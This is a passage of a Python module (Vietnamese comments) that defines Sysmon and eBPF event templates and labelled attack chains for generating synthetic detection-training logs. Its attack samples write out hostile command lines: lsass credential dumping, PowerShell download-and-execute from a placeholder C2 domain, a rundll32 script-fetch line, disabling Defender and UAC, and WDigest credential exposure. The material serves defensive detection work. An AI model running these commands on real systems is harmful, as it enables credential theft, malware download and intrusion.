"""Mẫu sự kiện cho bộ sinh dữ liệu tổng hợp (Sysmon track W, eBPF track L, chuỗi tấn công T3).

Placeholder `{...}` được điền ngẫu nhiên có seed bởi `pipeline.data.synth.Filler`.
Trọng số `w` theo loại host: (máy trạm, máy chủ, máy quản trị).
"""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class WinTpl:
    code: str
    proc: str
    parent: str | None = None
    cmd: str | None = None
    target: str | None = None
    system_user: bool = False
    w: tuple[float, float, float] = (1.0, 1.0, 1.0)


CHROME = r'"C:\Program Files\Google\Chrome\Application\chrome.exe"'
EDGE = r'"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"'
OFFICE = r"C:\Program Files\Microsoft Office\root\Office16"

WIN_BENIGN: tuple[WinTpl, ...] = (
    # --- Process create (1) ---
    WinTpl(
        "1",
        "chrome.exe",
        "explorer.exe",
        CHROME + " --type=renderer --lang=en-US --renderer-client-id={n3}",
        w=(8, 0.5, 3),
    ),
    WinTpl(
        "1",
        "msedge.exe",
        "explorer.exe",
        EDGE + " --type=utility --utility-sub-type=network.mojom.NetworkService",
        w=(4, 0.5, 2),
    ),
    WinTpl("1", "OUTLOOK.EXE", "explorer.exe", '"' + OFFICE + r'\OUTLOOK.EXE" /recycle', w=(1.5, 0, 1)),
    WinTpl(
        "1",
        "WINWORD.EXE",
        "explorer.exe",
        '"' + OFFICE + r'\WINWORD.EXE" /n "C:\Users\{user}\Documents\{doc}.docx"',
        w=(2, 0, 0.5),
    ),
    WinTpl(
        "1",
        "EXCEL.EXE",
        "explorer.exe",
        '"' + OFFICE + r'\EXCEL.EXE" "C:\Users\{user}\Documents\{doc}.xlsx"',
        w=(1.5, 0, 0.5),
    ),
    WinTpl("1", "notepad.exe", "explorer.exe", r"notepad.exe C:\Users\{user}\Desktop\{doc}.txt", w=(0.8, 0.1, 0.8)),
    WinTpl("1", "cmd.exe", "explorer.exe", r'"C:\Windows\system32\cmd.exe"', w=(0.4, 0.3, 2)),
    WinTpl(
        "1",
        "powershell.exe",
        "explorer.exe",
        r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"',
        w=(0.3, 0.3, 2),
    ),
    WinTpl(
        "1",
        "powershell.exe",
        "svchost.exe",
        r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\CCM\SystemTemp\{guid}.ps1",
        system_user=True,
        w=(0.4, 0.6, 0.4),
    ),
    WinTpl(
        "1",
        "svchost.exe",
        "services.exe",
        r"C:\Windows\system32\svchost.exe -k {svcgroup} -p -s {svc}",
        system_user=True,
        w=(3, 4, 3),
    ),
    WinTpl("1", "taskhostw.exe", "svchost.exe", "taskhostw.exe {{{guid}}}", w=(1.5, 1, 1.5)),
    WinTpl("1", "conhost.exe", "cmd.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", w=(0.6, 0.5, 2)),
    WinTpl(
        "1",
        "MpCmdRun.exe",
        "MsMpEng.exe",
        r'"C:\ProgramData\Microsoft\Windows Defender\platform\MpCmdRun.exe" '
        r"-SignatureUpdate -ScheduleJob -RestrictPrivileges",
        system_user=True,
        w=(0.3, 0.3, 0.3),
    ),
    WinTpl(
        "1",
        "SearchProtocolHost.exe",
        "SearchIndexer.exe",
        r'"C:\Windows\system32\SearchProtocolHost.exe" Global\UsGthrFltPipeMssGthrPipe{n2}',
        system_user=True,
        w=(1.2, 0.8, 1),
    ),
    WinTpl(
        "1",
        "backgroundTaskHost.exe",
        "svchost.exe",
        r'"C:\Windows\system32\backgroundTaskHost.exe" -ServerName:App.AppXmtcan0h2tfbfy7k9kmgxhq8y3sv0x0fp.mca',
        w=(1, 0.2, 0.8),
    ),
    WinTpl(
        "1",
        "WmiPrvSE.exe",
        "svchost.exe",
        r"C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding",
        system_user=True,
        w=(0.5, 0.8, 0.6),
    ),
    WinTpl("1", "gpupdate.exe", "svchost.exe", "gpupdate.exe /target:computer", system_user=True, w=(0.2, 0.3, 0.2)),
    WinTpl("1", "whoami.exe", "cmd.exe", "whoami", w=(0.05, 0.1, 0.6)),
    WinTpl("1", "ipconfig.exe", "cmd.exe", "ipconfig /all", w=(0.08, 0.1, 0.6)),
    WinTpl("1", "net.exe", "cmd.exe", r"net use Z: \\{fileserver}\Shares", w=(0.15, 0.05, 0.4)),
    WinTpl(
        "1",
        "rundll32.exe",
        "explorer.exe",
        r"rundll32.exe C:\Windows\system32\shell32.dll,Control_RunDLL {cpl}",
        w=(0.1, 0.05, 0.3),
    ),
    WinTpl(
        "1",
        "reg.exe",
        "cmd.exe",
        r"reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s",
        w=(0.02, 0.05, 0.5),
    ),
    WinTpl("1", "schtasks.exe", "cmd.exe", "schtasks.exe /query /fo LIST /v", w=(0.02, 0.05, 0.4)),
    # Hoạt động quản trị hợp lệ – âm khó (giống di chuyển ngang)
    WinTpl("1", "PsExec64.exe", "cmd.exe", r"PsExec64.exe \\{peer} -accepteula ipconfig /all", w=(0, 0, 0.5)),
    WinTpl("1", "PSEXESVC.exe", "services.exe", r"C:\Windows\PSEXESVC.exe", system_user=True, w=(0, 0.25, 0)),
    WinTpl("1", "wmic.exe", "cmd.exe", r"wmic /node:{peer_ip} os get caption,version", w=(0, 0, 0.5)),
    WinTpl(
        "1",
        "powershell.exe",
        "cmd.exe",
        "powershell.exe -Command Invoke-Command -ComputerName {peer} -ScriptBlock {{Get-Service wuauserv}}",
        w=(0, 0, 0.4),
    ),
    WinTpl("1", "mstsc.exe", "explorer.exe", r'"C:\Windows\system32\mstsc.exe" /v:{peer}', w=(0.02, 0, 0.4)),
    # --- Network (3) ---
    WinTpl("3", "chrome.exe", target="{ext_ip}:443", w=(9, 0.3, 3)),
    WinTpl("3", "msedge.exe", target="{ext_ip}:443", w=(4, 0.3, 2)),
    WinTpl("3", "OUTLOOK.EXE", target="{ext_ip}:443", w=(2, 0, 1)),
    WinTpl("3", "Teams.exe", target="{ext_ip}:{teams_port}", w=(2.5, 0, 1)),
    WinTpl("3", "svchost.exe", target="{ext_ip}:443", system_user=True, w=(3, 3, 3)),
    WinTpl("3", "svchost.exe", target="10.0.0.10:135", system_user=True, w=(0.6, 1, 0.8)),
    WinTpl("3", "System", target="{fileserver_ip}:445", system_user=True, w=(1.2, 0.2, 1)),
    WinTpl("3", "System", target="{ws_ip}:445", system_user=True, w=(0.05, 2.5, 0.2)),
    WinTpl("3", "lsass.exe", target="10.0.0.10:88", system_user=True, w=(0.8, 1.2, 1)),
    WinTpl("3", "MsMpEng.exe", target="{ext_ip}:443", system_user=True, w=(0.6, 0.6, 0.6)),
    WinTpl("3", "PsExec64.exe", target="{peer_ip}:445", w=(0, 0, 0.4)),
    WinTpl("3", "mstsc.exe", target="{peer_ip}:3389", w=(0, 0, 0.4)),
    WinTpl("3", "wmic.exe", target="{peer_ip}:135", w=(0, 0, 0.3)),
    # --- Image load (7) ---
    WinTpl("7", "chrome.exe", target=r"C:\Windows\System32\{dll}.dll", w=(5, 0.2, 2)),
    WinTpl("7", "explorer.exe", target=r"C:\Windows\System32\{dll}.dll", w=(2, 0.3, 1.5)),
    WinTpl("7", "svchost.exe", target=r"C:\Windows\System32\{dll}.dll", system_user=True, w=(3, 4, 3)),
    WinTpl(
        "7",
        "powershell.exe",
        target=r"C:\Windows\assembly\NativeImages_v4.0.30319_64\System.Management.A#\{hex}"
        r"\System.Management.Automation.ni.dll",
        w=(0.4, 0.6, 1.5),
    ),
    WinTpl("7", "powershell.exe", target=r"C:\Windows\System32\amsi.dll", w=(0.3, 0.5, 1.2)),
    WinTpl("7", "rundll32.exe", target=r"C:\Windows\System32\shell32.dll", w=(0.1, 0.05, 0.3)),
    # --- Process access (10) ---
    WinTpl("10", "svchost.exe", target=r"C:\Windows\system32\lsass.exe", system_user=True, w=(0.5, 0.8, 0.6)),
    WinTpl("10", "MsMpEng.exe", target=r"C:\Windows\system32\lsass.exe", system_user=True, w=(0.4, 0.5, 0.4)),
    WinTpl(
        "10",
        "csrss.exe",
        target=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        system_user=True,
        w=(1.2, 0.1, 0.6),
    ),
    WinTpl("10", "explorer.exe", target=r"C:\Windows\system32\svchost.exe", w=(0.6, 0.3, 0.6)),
    WinTpl("10", "taskmgr.exe", target=r"C:\Windows\system32\{sysproc}", w=(0.05, 0.05, 0.3)),
    # --- File create (11) / delete (23) ---
    WinTpl(
        "11",
        "chrome.exe",
        target=r"C:\Users\{user}\AppData\Local\Google\Chrome\User Data\Default\Cache\Cache_Data\f_{hex6}",
        w=(6, 0.1, 2),
    ),
    WinTpl(
        "11",
        "OUTLOOK.EXE",
        target=r"C:\Users\{user}\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook"
        r"\{hex}\{doc}.pdf",
        w=(1, 0, 0.5),
    ),
    WinTpl("11", "WINWORD.EXE", target=r"C:\Users\{user}\Documents\~${doc}.docx", w=(1.2, 0, 0.3)),
    WinTpl("11", "svchost.exe", target=r"C:\Windows\Prefetch\{pf}-{hex}.pf", system_user=True, w=(1.5, 1.5, 1.5)),
    WinTpl(
        "11",
        "MsMpEng.exe",
        target=r"C:\ProgramData\Microsoft\Windows Defender\Scans\History\{hex}.bin",
        system_user=True,
        w=(0.5, 0.5, 0.5),
    ),
    WinTpl("11", "explorer.exe", target=r"C:\Users\{user}\Downloads\{doc}.zip", w=(0.6, 0, 0.4)),
    WinTpl("11", "System", target=r"C:\Shares\{dept}\{doc}.xlsx", system_user=True, w=(0, 3, 0)),
    WinTpl(
        "11",
        "powershell.exe",
        target=r"C:\Users\{user}\AppData\Local\Temp\__PSScriptPolicyTest_{hex}.ps1",
        w=(0.3, 0.4, 1.2),
    ),
    WinTpl(
        "23",
        "chrome.exe",
        target=r"C:\Users\{user}\AppData\Local\Google\Chrome\User Data\Default\Cache\Cache_Data\f_{hex6}",
        w=(1.5, 0, 0.5),
    ),
    # --- Registry (12/13) ---
    WinTpl(
        "13",
        "svchost.exe",
        target=r"HKLM\System\CurrentControlSet\Services\{svc}\Parameters\{regval}",
        system_user=True,
        w=(2, 3, 2),
    ),
    WinTpl(
        "13",
        "explorer.exe",
        target=r"HKU\{sid}\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs"
        r"\.docx",
        w=(1.5, 0, 0.8),
    ),
    WinTpl(
        "13",
        "OneDrive.exe",
        target=r"HKU\{sid}\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive",
        w=(0.3, 0, 0.2),
    ),
    WinTpl(
        "12",
        "MsMpEng.exe",
        target=r"HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\{regval}",
        system_user=True,
        w=(0.4, 0.4, 0.4),
    ),
    WinTpl("13", "Teams.exe", target=r"HKU\{sid}\Software\Microsoft\Office\Teams\{regval}", w=(1, 0, 0.5)),
    WinTpl(
        "13",
        "services.exe",
        target=r"HKLM\System\CurrentControlSet\Services\PSEXESVC\ImagePath",
        system_user=True,
        w=(0, 0.2, 0),
    ),
    # --- DNS (22) ---
    WinTpl("22", "chrome.exe", target="www.{site}", w=(6, 0.2, 2)),
    WinTpl("22", "svchost.exe", target="{dns_internal}", system_user=True, w=(2, 2, 2)),
    WinTpl("22", "OUTLOOK.EXE", target="outlook.office365.com", w=(1, 0, 0.5)),
    WinTpl("22", "Teams.exe", target="teams.microsoft.com", w=(1, 0, 0.5)),
    WinTpl("22", "MsMpEng.exe", target="wdcp.microsoft.com", system_user=True, w=(0.4, 0.4, 0.4)),
    # --- Terminate (5) / pipes (17,18) ---
    WinTpl("5", "chrome.exe", w=(2, 0.1, 1)),
    WinTpl("5", "conhost.exe", w=(0.6, 0.5, 1.5)),
    WinTpl("5", "svchost.exe", system_user=True, w=(1, 1.5, 1)),
    WinTpl("17", "chrome.exe", target=r"\mojo.{n4}.{n4}.{n5}", w=(1, 0, 0.5)),
    WinTpl("18", "svchost.exe", target=r"\lsarpc", system_user=True, w=(0.3, 0.6, 0.3)),
)


@dataclass(frozen=True)
class Step:
    """Một sự kiện trong chuỗi tấn công; `on` = 'src' | 'dst'; `gap` = giây tối đa sau bước trước."""

    on: str
    tpl: WinTpl
    gap: float = 8.0


def _s(
    on: str,
    code: str,
    proc: str,
    parent: str | None = None,
    cmd: str | None = None,
    target: str | None = None,
    system_user: bool = False,
    gap: float = 8.0,
) -> Step:
    return Step(on, WinTpl(code, proc, parent, cmd, target, system_user), gap)


FILLERS_DST: tuple[Step, ...] = (
    _s("dst", "7", "cmd.exe", target=r"C:\Windows\System32\{dll}.dll", gap=2),
    _s("dst", "22", "svchost.exe", target="{dns_internal}", system_user=True, gap=20),
    _s("dst", "3", "svchost.exe", target="{ext_ip}:443", system_user=True, gap=20),
    _s("dst", "1", "conhost.exe", "cmd.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", gap=2),
    _s("dst", "5", "conhost.exe", gap=10),
    _s("dst", "11", "svchost.exe", target=r"C:\Windows\Prefetch\{pf}-{hex}.pf", system_user=True, gap=15),
    _s(
        "dst",
        "13",
        "svchost.exe",
        target=r"HKLM\System\CurrentControlSet\Services\{svc}\Parameters\{regval}",
        system_user=True,
        gap=20,
    ),
)

DISCOVERY = (
    "whoami",
    "hostname",
    "ipconfig /all",
    'net group "domain admins" /domain',
    "net localgroup administrators",
    "systeminfo",
    "tasklist /v",
    r"dir C:\Users",
    "quser",
    "netstat -ano",
)

EORS_PSEXEC: tuple[Step, ...] = (
    _s("src", "1", "cmd.exe", "explorer.exe", r'"C:\Windows\system32\cmd.exe"'),
    _s("src", "1", "{psexec}", "cmd.exe", r"{psexec} \\{dst_ip} -u CORP\{user} -p {pw} -accepteula -s cmd.exe"),
    _s("src", "3", "{psexec}", target="{dst_ip}:445", gap=2),
    _s("dst", "3", "System", target="{dst_ip}:445", system_user=True, gap=2),
    _s("dst", "11", "System", target=r"C:\Windows\PSEXESVC.exe", system_user=True, gap=2),
    _s(
        "dst",
        "13",
        "services.exe",
        target=r"HKLM\System\CurrentControlSet\Services\PSEXESVC\ImagePath",
        system_user=True,
        gap=2,
    ),
    _s("dst", "1", "PSEXESVC.exe", "services.exe", r"C:\Windows\PSEXESVC.exe", system_user=True, gap=2),
    _s("dst", "17", "PSEXESVC.exe", target=r"\PSEXESVC-{src_name}-{n4}-stdin", system_user=True, gap=2),
    _s("dst", "1", "cmd.exe", "PSEXESVC.exe", '"cmd.exe"', system_user=True, gap=3),
    _s("dst", "1", "{disc_exe}", "cmd.exe", "{disc}", system_user=True, gap=25),
    _s("dst", "1", "{disc_exe}", "cmd.exe", "{disc}", system_user=True, gap=25),
    _s("dst", "1", "{disc_exe}", "cmd.exe", "{disc}", system_user=True, gap=25),
)

EORS_WMIC: tuple[Step, ...] = (
    _s(
        "src",
        "1",
        "wmic.exe",
        "cmd.exe",
        r'wmic /node:{dst_ip} /user:CORP\{user} /password:{pw} process call create "cmd.exe /c {payload}"',
    ),
    _s("src", "3", "wmic.exe", target="{dst_ip}:135", gap=2),
    _s(
        "dst",
        "1",
        "WmiPrvSE.exe",
        "svchost.exe",
        r"C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding",
        system_user=True,
        gap=3,
    ),
    _s("dst", "1", "cmd.exe", "WmiPrvSE.exe", "cmd.exe /c {payload}", gap=2),
    _s("dst", "11", "cmd.exe", target=r"C:\Windows\Temp\{hex}.txt", gap=2),
    _s("dst", "1", "{disc_exe}", "cmd.exe", "{disc}", gap=20),
)

EORS_SERVICE: tuple[Step, ...] = (
    _s(
        "src",
        "1",
        "sc.exe",
        "cmd.exe",
        r'sc.exe \\{dst_ip} create {svcname} binPath= "C:\Windows\Temp\{svcname}.exe" start= demand',
    ),
    _s("src", "3", "sc.exe", target="{dst_ip}:135", gap=1),
    _s("src", "1", "sc.exe", "cmd.exe", r"sc.exe \\{dst_ip} start {svcname}", gap=10),
    _s("dst", "11", "System", target=r"C:\Windows\Temp\{svcname}.exe", system_user=True, gap=3),
    _s(
        "dst",
        "13",
        "services.exe",
        target=r"HKLM\System\CurrentControlSet\Services\{svcname}\ImagePath",
        system_user=True,
        gap=3,
    ),
    _s("dst", "1", "{svcname}.exe", "services.exe", r"C:\Windows\Temp\{svcname}.exe", system_user=True, gap=4),
    _s("dst", "3", "{svcname}.exe", target="{ext_ip}:{c2_port}", system_user=True, gap=5),
    _s("dst", "22", "{svcname}.exe", target="{c2_domain}", system_user=True, gap=2),
)

EOHT_WMIEXEC: tuple[Step, ...] = (
    _s("dst", "3", "svchost.exe", target="{dst_ip}:135", system_user=True),
    _s(
        "dst",
        "1",
        "WmiPrvSE.exe",
        "svchost.exe",
        r"C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding",
        system_user=True,
        gap=3,
    ),
    _s("dst", "1", "cmd.exe", "WmiPrvSE.exe", r"cmd.exe /Q /c cd \ 1> \\127.0.0.1\ADMIN$\__{n10}.{n6} 2>&1", gap=3),
    _s("dst", "1", "cmd.exe", "WmiPrvSE.exe", r"cmd.exe /Q /c {disc} 1> \\127.0.0.1\ADMIN$\__{n10}.{n6} 2>&1", gap=15),
    _s("dst", "1", "cmd.exe", "WmiPrvSE.exe", r"cmd.exe /Q /c {disc} 1> \\127.0.0.1\ADMIN$\__{n10}.{n6} 2>&1", gap=15),
    _s("dst", "11", "cmd.exe", target=r"C:\Windows\__{n10}.{n6}", gap=2),
    _s("dst", "23", "svchost.exe", target=r"C:\Windows\__{n10}.{n6}", system_user=True, gap=5),
)

EOHT_SMBEXEC: tuple[Step, ...] = (
    _s("dst", "3", "System", target="{dst_ip}:445", system_user=True),
    _s(
        "dst",
        "13",
        "services.exe",
        target=r"HKLM\System\CurrentControlSet\Services\{svcname}\ImagePath",
        system_user=True,
        gap=2,
    ),
    _s(
        "dst",
        "1",
        "cmd.exe",
        "services.exe",
        r"C:\Windows\system32\cmd.exe /Q /c echo {disc} ^> \\127.0.0.1\C$\__output 2^>^&1 > "
        r"C:\Windows\TEMP\execute.bat & C:\Windows\system32\cmd.exe /Q /c C:\Windows\TEMP\execute.bat & "
        r"del C:\Windows\TEMP\execute.bat",
        system_user=True,
        gap=2,
    ),
    _s("dst", "11", "cmd.exe", target=r"C:\Windows\Temp\execute.bat", system_user=True, gap=1),
    _s("dst", "11", "cmd.exe", target=r"C:\__output", system_user=True, gap=2),
    _s("dst", "1", "{disc_exe}", "cmd.exe", "{disc}", system_user=True, gap=2),
)

LATERAL_CHAINS: tuple[tuple[str, tuple[Step, ...], float], ...] = (
    ("EoRS", EORS_PSEXEC, 0.30),
    ("EoRS", EORS_WMIC, 0.22),
    ("EoRS", EORS_SERVICE, 0.13),
    ("EoHT", EOHT_WMIEXEC, 0.20),
    ("EoHT", EOHT_SMBEXEC, 0.15),
)

# --- Mẫu "EVTX-ATTACK-SAMPLES" tổng hợp cho T3 (technique không có trong train/val) ---
T3_SAMPLES: tuple[tuple[str, str, tuple[Step, ...]], ...] = (
    (
        "evtx_t1003_001_a",
        "T1003.001",
        (
            _s("dst", "1", "cmd.exe", "explorer.exe", r'"C:\Windows\system32\cmd.exe"'),
            _s(
                "dst",
                "1",
                "procdump64.exe",
                "cmd.exe",
                r"procdump64.exe -accepteula -ma lsass.exe C:\Users\Public\ls.dmp",
            ),
            _s("dst", "7", "procdump64.exe", target=r"C:\Windows\System32\dbghelp.dll", gap=1),
            _s("dst", "10", "procdump64.exe", target=r"C:\Windows\system32\lsass.exe", gap=1),
            _s("dst", "11", "procdump64.exe", target=r"C:\Users\Public\ls.dmp", gap=2),
            _s("dst", "5", "procdump64.exe", gap=3),
            _s("dst", "1", "conhost.exe", "cmd.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", gap=1),
        ),
    ),
    (
        "evtx_t1003_001_b",
        "T1003.001",
        (
            _s(
                "dst",
                "1",
                "rundll32.exe",
                "powershell.exe",
                r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump {n3} C:\Windows\Temp\out.dmp full",
            ),
            _s("dst", "7", "rundll32.exe", target=r"C:\Windows\System32\comsvcs.dll", gap=1),
            _s("dst", "10", "rundll32.exe", target=r"C:\Windows\system32\lsass.exe", gap=1),
            _s("dst", "11", "rundll32.exe", target=r"C:\Windows\Temp\out.dmp", gap=3),
            _s("dst", "5", "rundll32.exe", gap=4),
        ),
    ),
    (
        "evtx_t1059_001_a",
        "T1059.001",
        (
            _s("dst", "1", "powershell.exe", "cmd.exe", "powershell.exe -nop -w hidden -enc {b64}"),
            _s("dst", "7", "powershell.exe", target=r"C:\Windows\System32\amsi.dll", gap=1),
            _s(
                "dst",
                "11",
                "powershell.exe",
                target=r"C:\Users\{user}\AppData\Local\Temp\__PSScriptPolicyTest_{hex}.ps1",
                gap=1,
            ),
            _s("dst", "22", "powershell.exe", target="raw.githubusercontent.com", gap=3),
            _s("dst", "3", "powershell.exe", target="{ext_ip}:443", gap=1),
            _s(
                "dst",
                "1",
                "powershell.exe",
                "powershell.exe",
                "powershell.exe -nop -c IEX (New-Object Net.WebClient).DownloadString('https://{c2_domain}/a.ps1')",
                gap=4,
            ),
            _s("dst", "3", "powershell.exe", target="{ext_ip}:443", gap=2),
        ),
    ),
    (
        "evtx_t1547_001_a",
        "T1547.001",
        (
            _s(
                "dst",
                "1",
                "reg.exe",
                "cmd.exe",
                r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater "
                r'/t REG_SZ /d "C:\Users\Public\updater.exe" /f',
            ),
            _s(
                "dst", "13", "reg.exe", target=r"HKU\{sid}\Software\Microsoft\Windows\CurrentVersion\Run\Updater", gap=1
            ),
            _s(
                "dst",
                "11",
                "cmd.exe",
                target=r"C:\Users\{user}\AppData\Roaming\Microsoft\Windows\Start Menu\Programs"
                r"\Startup\update.lnk",
                gap=5,
            ),
            _s("dst", "11", "cmd.exe", target=r"C:\Users\Public\updater.exe", gap=3),
            _s("dst", "5", "reg.exe", gap=1),
        ),
    ),
    (
        "evtx_t1218_011_a",
        "T1218.011",
        (
            _s(
                "dst",
                "1",
                "rundll32.exe",
                "cmd.exe",
                r'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";'
                r'document.write();GetObject("script:https://{c2_domain}/p.sct")',
            ),
            _s("dst", "7", "rundll32.exe", target=r"C:\Windows\System32\mshtml.dll", gap=1),
            _s("dst", "7", "rundll32.exe", target=r"C:\Windows\System32\jscript.dll", gap=1),
            _s("dst", "7", "rundll32.exe", target=r"C:\Windows\System32\scrobj.dll", gap=1),
            _s("dst", "22", "rundll32.exe", target="{c2_domain}", gap=1),
            _s("dst", "3", "rundll32.exe", target="{ext_ip}:443", gap=1),
        ),
    ),
    (
        "evtx_t1021_002_a",
        "T1021.002",
        (
            _s("dst", "1", "net.exe", "cmd.exe", r"net use \\{peer_ip}\ADMIN$ /user:CORP\administrator {pw}"),
            _s("dst", "3", "System", target="{peer_ip}:445", system_user=True, gap=1),
            _s(
                "dst",
                "1",
                "cmd.exe",
                "cmd.exe",
                r"cmd.exe /c copy C:\Users\Public\svc.exe \\{peer_ip}\ADMIN$\svc.exe",
                gap=6,
            ),
            _s("dst", "3", "System", target="{peer_ip}:445", system_user=True, gap=1),
            _s("dst", "1", "net.exe", "cmd.exe", r"net use \\{peer_ip}\ADMIN$ /delete", gap=10),
        ),
    ),
    (
        "evtx_t1059_001_b",
        "T1059.001",
        (
            _s(
                "dst",
                "1",
                "cmd.exe",
                "WINWORD.EXE",
                r"cmd.exe /c powershell.exe -ep bypass -w hidden -c $c=New-Object "
                r"Net.WebClient;$c.DownloadFile('https://{c2_domain}/u.exe','C:\Users\Public\u.exe')",
            ),
            _s(
                "dst",
                "1",
                "powershell.exe",
                "cmd.exe",
                r"powershell.exe -ep bypass -w hidden -c $c=New-Object "
                r"Net.WebClient;$c.DownloadFile('https://{c2_domain}/u.exe','C:\Users\Public\u.exe')",
                gap=1,
            ),
            _s("dst", "7", "powershell.exe", target=r"C:\Windows\System32\amsi.dll", gap=1),
            _s("dst", "22", "powershell.exe", target="{c2_domain}", gap=2),
            _s("dst", "3", "powershell.exe", target="{ext_ip}:443", gap=1),
            _s("dst", "11", "powershell.exe", target=r"C:\Users\Public\u.exe", gap=4),
        ),
    ),
    (
        "evtx_t1547_001_b",
        "T1547.001",
        (
            _s(
                "dst",
                "1",
                "powershell.exe",
                "explorer.exe",
                r"powershell.exe -c Set-ItemProperty -Path "
                r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name OneDriveSync -Value C:\Users\Public\sync.exe",  # noqa: E501
            ),
            _s(
                "dst",
                "13",
                "powershell.exe",
                target=r"HKU\{sid}\Software\Microsoft\Windows\CurrentVersion\Run\OneDriveSync",
                gap=1,
            ),
            _s("dst", "5", "powershell.exe", gap=2),
        ),
    ),
    (
        "evtx_t1218_011_b",
        "T1218.011",
        (
            _s("dst", "11", "explorer.exe", target=r"C:\Users\{user}\Downloads\invoice_{n4}.dll"),
            _s(
                "dst",
                "1",
                "rundll32.exe",
                "explorer.exe",
                r"rundll32.exe C:\Users\{user}\Downloads\invoice_{n4}.dll,DllRegisterServer",
                gap=12,
            ),
            _s("dst", "7", "rundll32.exe", target=r"C:\Users\{user}\Downloads\invoice_{n4}.dll", gap=1),
            _s("dst", "3", "rundll32.exe", target="{ext_ip}:8443", gap=3),
            _s("dst", "22", "rundll32.exe", target="{c2_domain}", gap=1),
        ),
    ),
    (
        "evtx_t1021_002_b",
        "T1021.002",
        (
            _s("dst", "1", "cmd.exe", "cmd.exe", r"cmd.exe /c dir \\{peer_ip}\C$\Users"),
            _s("dst", "3", "System", target="{peer_ip}:445", system_user=True, gap=1),
            _s(
                "dst",
                "1",
                "cmd.exe",
                "cmd.exe",
                r"cmd.exe /c copy \\{peer_ip}\C$\Users\Public\loot.zip C:\Users\Public",
                gap=8,
            ),
            _s("dst", "11", "cmd.exe", target=r"C:\Users\Public\loot.zip", gap=2),
        ),
    ),
    (
        "evtx_t1112_b",
        "T1112",
        (
            _s(
                "dst",
                "1",
                "reg.exe",
                "cmd.exe",
                r"reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System "
                r"/v EnableLUA /t REG_DWORD /d 0 /f",
            ),
            _s(
                "dst",
                "13",
                "reg.exe",
                target=r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA",
                system_user=True,
                gap=1,
            ),
            _s(
                "dst",
                "1",
                "reg.exe",
                "cmd.exe",
                r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced"
                r" /v Hidden /t REG_DWORD /d 2 /f",
                gap=4,
            ),
            _s(
                "dst",
                "13",
                "reg.exe",
                target=r"HKU\{sid}\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Hidden",
                gap=1,
            ),
        ),
    ),
    (
        "evtx_t1112_a",
        "T1112",
        (
            _s(
                "dst",
                "1",
                "reg.exe",
                "cmd.exe",
                r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" '
                r"/v DisableAntiSpyware /t REG_DWORD /d 1 /f",
            ),
            _s(
                "dst",
                "13",
                "reg.exe",
                target=r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware",
                system_user=True,
                gap=1,
            ),
            _s(
                "dst",
                "1",
                "reg.exe",
                "cmd.exe",
                r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest"
                r" /v UseLogonCredential /t REG_DWORD /d 1 /f",
                gap=5,
            ),
            _s(
                "dst",
                "13",
                "reg.exe",
                target=r"HKLM\System\CurrentControlSet\Control\SecurityProviders\WDigest"
                r"\UseLogonCredential",
                system_user=True,
                gap=1,
            ),
            _s("dst", "5", "reg.exe", gap=1),
        ),
    ),
)


@dataclass(frozen=True)
class LinTpl:
    event_name: str
    proc: str
    parent: str
    args: str | None = None
    target: str | None = None
    ret: str = "zero"
    uid: str = "root"
    w: float = 1.0
    sus: bool = False


_PATH = "[{{'name': 'pathname', 'type': 'const char*', 'value': '{path}'}}, {{'name': 'flags', 'type': 'int', 'value': '{flags}'}}]"  # noqa: E501
_FD = "[{{'name': 'fd', 'type': 'int', 'value': {fd}}}]"
_CONNECT = "[{{'name': 'sockfd', 'type': 'int', 'value': {fd}}}, {{'name': 'addr', 'type': 'struct sockaddr*', 'value': {{'sa_family': 'AF_INET', 'sin_port': '{port}', 'sin_addr': '{ip}'}}}}]"  # noqa: E501
_EXEC = "[{{'name': 'pathname', 'type': 'const char*', 'value': '{path}'}}, {{'name': 'argv', 'type': 'const char**', 'value': {argv}}}]"  # noqa: E501

LIN_BENIGN: tuple[LinTpl, ...] = (
    LinTpl("openat", "systemd", "systemd", _PATH, "{sys_path}", "pos", w=4),
    LinTpl("close", "systemd", "systemd", _FD, w=4),
    LinTpl("openat", "systemd-journal", "systemd", _PATH, "/var/log/journal/{hex}/system.journal", "pos", w=3),
    LinTpl("security_file_open", "systemd-journal", "systemd", _PATH, "/run/log/journal/{hex}", "zero", w=1.5),
    LinTpl("openat", "amazon-ssm-agen", "systemd", _PATH, "/var/lib/amazon/ssm/{hex}/document/state", "pos", w=3),
    LinTpl("connect", "amazon-ssm-agen", "systemd", _CONNECT, "{aws_ip}:443", "neg", w=2),
    LinTpl(
        "socket",
        "amazon-ssm-agen",
        "systemd",
        "[{{'name': 'domain', 'type': 'int', 'value': 'AF_INET'}}]",
        None,
        "pos",
        w=1.5,
    ),
    LinTpl("close", "amazon-ssm-agen", "systemd", _FD, w=3),
    LinTpl("openat", "sshd", "sshd", _PATH, "/etc/ssh/sshd_config", "pos", w=0.8),
